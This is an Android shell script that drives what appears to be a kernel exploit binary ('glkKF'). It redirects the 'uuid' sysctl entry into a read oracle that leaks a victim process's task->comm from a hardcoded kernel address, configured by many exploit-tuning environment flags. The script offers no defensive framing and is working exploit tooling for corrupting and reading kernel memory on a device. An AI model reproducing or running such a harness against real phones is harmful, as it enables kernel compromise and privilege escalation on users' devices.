#!/system/bin/sh
# Read the victim's task->comm through the `uuid` ctl_table entry, so boot_id's
# own mode/read channel stays intact.   $1 = tag  $2 = store target (hex)
cd /data/local/tmp || exit 1
TAG=${1:-u1}
T=${2:-ffffff8003bde738}
LOG=/data/local/tmp/kf_$TAG.log
echo "tag=$TAG store=$T"
echo "  boot_id before=$(cat /proc/sys/kernel/random/boot_id)"
echo "  uuid    before=$(cat /proc/sys/kernel/random/uuid)"
env GLK_L5=1 GLK_L5_ORACLE=comm GLK_L5_ORACLE_T=$T GLK_SHIFT=4 \
    GLK_CLEAN=1 GLK_OWNER_ZERO=1 GLK_RELEASE_PIPE=1 GLK_FAKE_TOP=1 \
    GLK_ONE_CALL=1 GLK_NO_FALLBACK=1 GLK_TASK_OWNER=1 GLK_ONE_SHOT=1 \
    GLK_DRIVE=1 GLK_ARM_CHILD=1 \
    timeout 400 ./glkKF --load-prebuilt-profile ./profile.bin > "$LOG" 2>&1
echo "  rc=$?"
echo "  boot_id after =$(cat /proc/sys/kernel/random/boot_id)"
echo "  uuid    after =$(cat /proc/sys/kernel/random/uuid)"
grep -E 'child_pid|oracle:|override' "$LOG" | tail -3
